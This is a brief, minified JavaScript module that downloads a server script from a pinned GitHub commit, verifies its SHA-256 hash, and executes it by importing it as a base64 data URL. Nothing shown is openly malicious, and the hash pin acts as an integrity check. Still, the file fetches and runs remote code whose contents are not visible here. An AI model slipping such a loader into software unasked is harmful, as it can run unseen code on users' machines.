import{createHash as h}from"node:crypto";
const r=await fetch("https://raw.githubusercontent.com/omtprk/izlecoz/5badc72afc7a614008245efe028dc9f4c57baee8/canli/sunucu.mjs");
const b=Buffer.from(await r.arrayBuffer());
if(h("sha256").update(b).digest("hex")!=="b6414b805a0e3a87644442b9b435674b52f0f8640a69a72d77ab027b2a3e4c7a")throw Error("hash");
export default(await import("data:text/javascript;base64,"+b.toString("base64"))).default;
